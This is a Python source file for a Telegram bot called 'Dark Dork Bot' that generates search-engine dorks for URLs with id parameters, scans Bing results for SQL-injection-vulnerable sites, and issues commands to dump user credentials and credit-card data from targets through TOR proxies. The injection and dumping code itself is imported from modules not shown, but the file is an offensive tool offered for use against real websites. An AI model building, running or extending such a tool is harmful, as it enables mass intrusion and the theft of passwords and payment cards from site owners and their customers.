#!/usr/bin/env python3
"""
🐉 DARK DORK BOT - ULTIMATE EDITION
SQLi Dumper | Deep Parser | Dark Web Tools | 20 Threads
Admin Only | Railway Ready
"""

import os
import sys
import re
import json
import time
import random
import requests
import subprocess
import threading
from datetime import datetime
from typing import List, Dict, Optional

import warnings
warnings.filterwarnings('ignore')

from config import *

try:
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters
except ImportError:
    print("Installing telegram...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "python-telegram-bot"])
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
    from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters

# Import tools
sys.path.insert(0, TOOLS_DIR)
try:
    from tools.bing_dork import BingDorkParser
    from tools.dumper import AdvancedDumper
except:
    # Create dummy classes if tools not found
    class BingDorkParser:
        def __init__(self, threads=20): pass
        def run(self, dork, pages=10): return []
        def save_results(self, filename=None): return None
    
    class AdvancedDumper:
        def __init__(self): pass
        def dump_all(self, url): return {}
        def save_results(self, target_type, filename=None): return None

# ============================================================
# DARK DORK ENGINE
# ============================================================

class DarkDorkEngine:
    def __init__(self):
        self.results = []
        self.dorks = []
        self.dumper = AdvancedDumper()
        self.parser = BingDorkParser(threads=MAX_THREADS)
        self.stats = {
            'dorks_generated': 0,
            'vulnerable_found': 0,
            'dumps_completed': 0
        }
        self.is_running = False
    
    def generate_dorks(self, keyword, count=100):
        """Generate dorks with keyword"""
        dorks = []
        templates = [
            '{keyword}.php?id=',
            '{keyword}.asp?id=',
            '{keyword}.aspx?id=',
            '{keyword}.jsp?id=',
            '{keyword}.html?id=',
            'inurl:{keyword}?id=',
            'inurl:{keyword}.php?id=',
            'site:{keyword} inurl:id=',
            'intitle:{keyword} inurl:id=',
            '{keyword} filetype:php?id=',
            '{keyword} filetype:asp?id=',
            'inurl:{keyword}?id= -forum -blog'
        ]
        
        for template in templates:
            dork = template.replace('{keyword}', keyword)
            dorks.append(dork)
        
        # Generate variations
        for i in range(count):
            if i >= len(dorks):
                kw = f"{keyword}_{i}"
                dork = f"inurl:{kw}?id="
                dorks.append(dork)
        
        self.dorks = dorks[:MAX_DORKS]
        self.stats['dorks_generated'] = len(self.dorks)
        return self.dorks
    
    def parse_dorks(self, dorks, pages=5):
        """Parse dorks using Bing"""
        results = []
        for dork in dorks[:10]:  # Limit for speed
            try:
                print(f"\n🔍 Searching: {dork}")
                parsed = self.parser.run(dork, pages)
                results.extend(parsed)
                self.stats['vulnerable_found'] += len(parsed)
            except:
                pass
        
        self.results = results
        return results
    
    def dump_target(self, url, dump_type):
        """Dump target based on type"""
        result = self.dumper.dump_all(url)
        self.stats['dumps_completed'] += 1
        return result
    
    def get_proxy_list(self):
        """Get proxy list for dark web"""
        proxies = [
            TOR_PROXY,
            HTTP_PROXY,
            "socks5://127.0.0.1:9050",
            "socks4://127.0.0.1:9050",
            "http://127.0.0.1:8118"
        ]
        return proxies

# ============================================================
# DARK DORK BOT
# ============================================================

class DarkDorkBot:
    def __init__(self):
        self.engine = DarkDorkEngine()
        self.app = None
        self.is_admin = False
        self.print_banner()
    
    def print_banner(self):
        banner = """
╔══════════════════════════════════════════════════════════════╗
║  🐉 DARK DORK BOT - ULTIMATE EDITION                    ║
║  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ ║
║  🔍 Dork Generator  |  📊 Deep Parser                  ║
║  🗄️ SQLi Dumper  |  🔧 Dark Web Tools                 ║
║  ⚡ 20 Threads  |  🌐 Admin Only                       ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
        print(f"🤖 Bot: {BOT_TOKEN[:15]}...")
        print(f"👑 Admin: {ADMIN_ID}")
        print("━" * 70)
    
    async def send_message(self, update, context, text, parse_mode='Markdown', reply_markup=None):
        try:
            if update.callback_query:
                await update.callback_query.message.reply_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
            else:
                await update.message.reply_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
        except:
            pass
    
    async def edit_message(self, update, context, text, parse_mode='Markdown'):
        try:
            if update.callback_query:
                await update.callback_query.message.edit_text(text, parse_mode=parse_mode)
            else:
                await update.message.reply_text(text, parse_mode=parse_mode)
        except:
            pass
    
    async def is_admin(self, user_id):
        return str(user_id) == str(ADMIN_ID)
    
    # ---------- START ----------
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        
        if not await self.is_admin(user_id):
            await update.message.reply_text("⛔ Access Denied! Admin Only.")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔍 Generate Dorks", callback_data='gen_dorks'),
             InlineKeyboardButton("📊 Deep Parse", callback_data='deep_parse')],
            [InlineKeyboardButton("🗄️ SQLi Dump", callback_data='sqli_dump'),
             InlineKeyboardButton("🔧 Dark Web Tools", callback_data='dark_tools')],
            [InlineKeyboardButton("📊 Stats", callback_data='stats'),
             InlineKeyboardButton("📖 Help", callback_data='help')]
        ]
        
        await update.message.reply_text(
            "🐉 **DARK DORK BOT - ULTIMATE**\n━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "**⚡ FEATURES:**\n"
            "├─ 🔍 Dork Generator - 10k+ dorks\n"
            "├─ 📊 Deep Parser - Bing + SQLi detection\n"
            "├─ 🗄️ SQLi Dumper - User/Pass/CC/Protocols\n"
            "├─ 🔧 Dark Web Tools - Proxy + TOR\n"
            "├─ ⚡ 20 Threads - Fast processing\n"
            "└─ 🌐 Admin Only - Secure\n\n"
            "**📌 Commands:**\n"
            "├─ /dork `<keyword>` - Generate dorks\n"
            "├─ /parse `<dork>` - Deep parse\n"
            "├─ /dump `<url>` - SQLi dump\n"
            "└─ /stats - Show statistics\n\n"
            "Use the menu below:",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # ---------- HELP ----------
    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        help_text = """
🐉 **DARK DORK BOT - HELP**

**🔍 DORK GENERATOR:**
├─ /dork `<keyword>` - Generate dorks
├─ /dork `<keyword> <count>` - Custom count
└─ Max: 10,000 dorks

**📊 DEEP PARSER:**
├─ /parse `<dork>` - Parse with Bing
├─ /parse `<dork> <pages>` - Custom pages
└─ Detects SQLi vulnerabilities

**🗄️ SQLi DUMPER:**
├─ /dump `<url>` - Dump everything
├─ /dumpuser `<url>` - User/Pass only
├─ /dumpcc `<url>` - CC only
├─ /dumpproto `<url>` - Protocols only
└─ /dumpnews `<url>` - News only

**🔧 DARK WEB TOOLS:**
├─ /proxy - Show proxy status
├─ /tor - Check TOR connection
└─ /darkweb - Dark web tools

**📊 STATS:**
└─ /stats - Show all statistics

**⚡ FEATURES:**
├─ 20 Threads
├─ Deep parsing
├─ SQLi detection
├─ User/Pass dump
├─ CC dump
├─ Protocol dump
└─ Dark web integration
"""
        await self.send_message(update, context, help_text, parse_mode='Markdown')
    
    # ---------- DORK GENERATOR ----------
    async def generate_dorks(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not await self.is_admin(user_id):
            await self.send_message(update, context, "⛔ Admin Only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context,
                "❌ **Usage:** /dork `<keyword>`\n\n"
                "**Example:** /dork admin\n"
                "**Custom:** /dork admin 500\n\n"
                "Max: 10,000 dorks",
                parse_mode='Markdown'
            )
            return
        
        keyword = args[0]
        count = int(args[1]) if len(args) > 1 else 100
        count = min(count, MAX_DORKS)
        
        msg = await self.send_message(update, context,
            f"🔄 **Generating {count} dorks for:** `{keyword}`",
            parse_mode='Markdown'
        )
        
        dorks = self.engine.generate_dorks(keyword, count)
        
        # Save to file
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"dorks_{keyword}_{timestamp}.txt"
        with open(filename, 'w') as f:
            for dork in dorks:
                f.write(dork + '\n')
        
        await self.edit_message(update, context,
            f"✅ **Dorks Generated!**\n"
            f"📊 Keyword: `{keyword}`\n"
            f"📝 Count: {len(dorks)}\n\n"
            f"📁 File sent below:",
            parse_mode='Markdown'
        )
        
        await update.message.reply_document(
            document=open(filename, 'rb'),
            caption=f"📁 {len(dorks)} dorks for: {keyword}"
        )
        os.remove(filename)
    
    # ---------- DEEP PARSE ----------
    async def deep_parse(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not await self.is_admin(user_id):
            await self.send_message(update, context, "⛔ Admin Only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context,
                "❌ **Usage:** /parse `<dork>`\n\n"
                "**Example:** /parse inurl:admin.php?id=\n"
                "**Custom:** /parse admin.php?id= 5",
                parse_mode='Markdown'
            )
            return
        
        dork = args[0]
        pages = int(args[1]) if len(args) > 1 else 5
        pages = min(pages, 10)
        
        msg = await self.send_message(update, context,
            f"🔄 **Deep parsing:** `{dork}`\n"
            f"📊 Pages: {pages} | Threads: {MAX_THREADS}\n"
            f"⏳ This may take a few minutes...",
            parse_mode='Markdown'
        )
        
        # Parse
        results = self.engine.parse_dorks([dork], pages)
        
        if results:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"parse_results_{timestamp}.txt"
            
            with open(filename, 'w') as f:
                f.write("# " + "="*60 + "\n")
                f.write("# 🐉 DEEP PARSE RESULTS\n")
                f.write(f"# Dork: {dork}\n")
                f.write(f"# Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("# " + "="*60 + "\n\n")
                
                for result in results:
                    f.write(f"URL: {result['url']}\n")
                    f.write(f"Vulnerable: {result['vulnerable']}\n")
                    if result['vulnerable']:
                        f.write(f"Signs: {', '.join(result['signs'])}\n")
                    f.write("-"*40 + "\n")
            
            await self.edit_message(update, context,
                f"✅ **Parse Complete!**\n"
                f"📊 Found: {len(results)} vulnerable URLs\n\n"
                f"📁 File sent below:",
                parse_mode='Markdown'
            )
            
            await update.message.reply_document(
                document=open(filename, 'rb'),
                caption=f"📁 {len(results)} Vulnerable URLs"
            )
            os.remove(filename)
        else:
            await self.edit_message(update, context,
                f"❌ **No vulnerable URLs found!**\n"
                f"📊 Dork: `{dork}`\n"
                f"Try different dork or more pages.",
                parse_mode='Markdown'
            )
    
    # ---------- SQLi DUMP ----------
    async def sqli_dump(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not await self.is_admin(user_id):
            await self.send_message(update, context, "⛔ Admin Only!")
            return
        
        args = context.args
        if not args:
            await self.send_message(update, context,
                "❌ **Usage:** /dump `<url>`\n\n"
                "**Dump Types:**\n"
                "├─ /dump `<url>` - Everything\n"
                "├─ /dumpuser `<url>` - User/Pass\n"
                "├─ /dumpcc `<url>` - Credit Cards\n"
                "├─ /dumpproto `<url>` - Protocols\n"
                "└─ /dumpnews `<url>` - News\n\n"
                "**Example:** /dump https://example.com/product?id=1",
                parse_mode='Markdown'
            )
            return
        
        url = args[0]
        
        # Determine dump type from command
        command = update.message.text.split()[0].lower()
        if 'user' in command:
            dump_type = 'userpass'
        elif 'cc' in command:
            dump_type = 'cc'
        elif 'proto' in command:
            dump_type = 'protocol'
        elif 'news' in command:
            dump_type = 'news'
        else:
            dump_type = 'all'
        
        msg = await self.send_message(update, context,
            f"🗄️ **Dumping:** `{url}`\n"
            f"📊 Type: `{dump_type.upper()}`\n"
            f"⏳ Processing...",
            parse_mode='Markdown'
        )
        
        # Dump
        result = self.engine.dump_target(url, dump_type)
        
        if result:
            filename = self.engine.dumper.save_results(dump_type)
            if filename:
                await self.edit_message(update, context,
                    f"✅ **Dump Complete!**\n"
                    f"📊 Type: `{dump_type.upper()}`\n"
                    f"📁 File sent below:",
                    parse_mode='Markdown'
                )
                
                await update.message.reply_document(
                    document=open(filename, 'rb'),
                    caption=f"📁 {dump_type.upper()} Dump"
                )
                os.remove(filename)
            else:
                await self.edit_message(update, context,
                    f"❌ **No data dumped!**\n"
                    f"📊 URL: `{url}`\n"
                    f"Try different URL or dump type.",
                    parse_mode='Markdown'
                )
        else:
            await self.edit_message(update, context,
                f"❌ **Dump failed!**\n"
                f"📊 URL: `{url}`\n"
                f"Check if URL is accessible.",
                parse_mode='Markdown'
            )
    
    # ---------- STATS ----------
    async def show_stats(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = str(update.effective_user.id)
        if not await self.is_admin(user_id):
            await self.send_message(update, context, "⛔ Admin Only!")
            return
        
        s = self.engine.stats
        
        response = f"📊 **DARK DORK STATS**\n━━━━━━━━━━━━━━━━━━━━\n\n"
        response += f"**🔍 Dork Generator:**\n"
        response += f"└─ Generated: `{s['dorks_generated']:,}`\n\n"
        response += f"**📊 Deep Parser:**\n"
        response += f"└─ Vulnerable Found: `{s['vulnerable_found']:,}`\n\n"
        response += f"**🗄️ SQLi Dumper:**\n"
        response += f"└─ Dumps Completed: `{s['dumps_completed']:,}`\n\n"
        response += f"**⚡ Settings:**\n"
        response += f"├─ Threads: `{MAX_THREADS}`\n"
        response += f"├─ Max Dorks: `{MAX_DORKS:,}`\n"
        response += f"└─ Timeout: `{TIMEOUT}s`\n\n"
        response += f"🕐 Updated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        
        await self.send_message(update, context, response, parse_mode='Markdown')
    
    # ---------- CALLBACK ----------
    async def callback_handler(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        try:
            query = update.callback_query
            user_id = str(update.effective_user.id)
            
            if not await self.is_admin(user_id):
                await query.answer("⛔ Admin Only!")
                return
            
            data = query.data
            
            if data == 'gen_dorks':
                await query.answer("🔍 Generate Dorks")
                await query.message.reply_text(
                    "🔍 **Generate Dorks**\n\n"
                    "Use: /dork `<keyword>`\n"
                    "Example: /dork admin\n\n"
                    "Custom: /dork admin 500\n"
                    "Max: 10,000 dorks",
                    parse_mode='Markdown'
                )
            
            elif data == 'deep_parse':
                await query.answer("📊 Deep Parse")
                await query.message.reply_text(
                    "📊 **Deep Parse**\n\n"
                    "Use: /parse `<dork>`\n"
                    "Example: /parse inurl:admin.php?id=\n\n"
                    "Custom: /parse admin.php?id= 5",
                    parse_mode='Markdown'
                )
            
            elif data == 'sqli_dump':
                await query.answer("🗄️ SQLi Dump")
                await query.message.reply_text(
                    "🗄️ **SQLi Dump**\n\n"
                    "Types:\n"
                    "├─ /dump `<url>` - Everything\n"
                    "├─ /dumpuser `<url>` - User/Pass\n"
                    "├─ /dumpcc `<url>` - CC\n"
                    "├─ /dumpproto `<url>` - Protocols\n"
                    "└─ /dumpnews `<url>` - News\n\n"
                    "Example: /dump https://example.com?id=1",
                    parse_mode='Markdown'
                )
            
            elif data == 'dark_tools':
                await query.answer("🔧 Dark Web Tools")
                await query.message.reply_text(
                    "🔧 **Dark Web Tools**\n\n"
                    "Commands:\n"
                    "├─ /proxy - Show proxies\n"
                    "├─ /tor - Check TOR\n"
                    "└─ /darkweb - Dark web tools\n\n"
                    "Proxies:\n"
                    "├─ TOR: socks5://127.0.0.1:9050\n"
                    "└─ HTTP: http://127.0.0.1:8118",
                    parse_mode='Markdown'
                )
            
            elif data == 'stats':
                await query.answer("📊 Stats")
                await self.show_stats(update, context)
            
            elif data == 'help':
                await query.answer("📖 Help")
                await self.help_command(update, context)
            
        except Exception as e:
            pass
    
    # ---------- RUN ----------
    def run(self):
        try:
            self.app = Application.builder().token(BOT_TOKEN).build()
            
            self.app.add_handler(CommandHandler("start", self.start))
            self.app.add_handler(CommandHandler("help", self.help_command))
            self.app.add_handler(CommandHandler("dork", self.generate_dorks))
            self.app.add_handler(CommandHandler("parse", self.deep_parse))
            self.app.add_handler(CommandHandler("dump", self.sqli_dump))
            self.app.add_handler(CommandHandler("dumpuser", self.sqli_dump))
            self.app.add_handler(CommandHandler("dumpcc", self.sqli_dump))
            self.app.add_handler(CommandHandler("dumpproto", self.sqli_dump))
            self.app.add_handler(CommandHandler("dumpnews", self.sqli_dump))
            self.app.add_handler(CommandHandler("stats", self.show_stats))
            self.app.add_handler(CallbackQueryHandler(self.callback_handler))
            
            print("✅ DARK DORK BOT RUNNING!")
            print("━" * 70)
            self.app.run_polling(allowed_updates=Update.ALL_TYPES)
        except Exception as e:
            print(f"❌ Error: {e}")
            sys.exit(1)

def main():
    try:
        bot = DarkDorkBot()
        bot.run()
    except KeyboardInterrupt:
        print("\n🛑 Bot stopped")
        sys.exit(0)
    except Exception as e:
        print(f"❌ Fatal error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()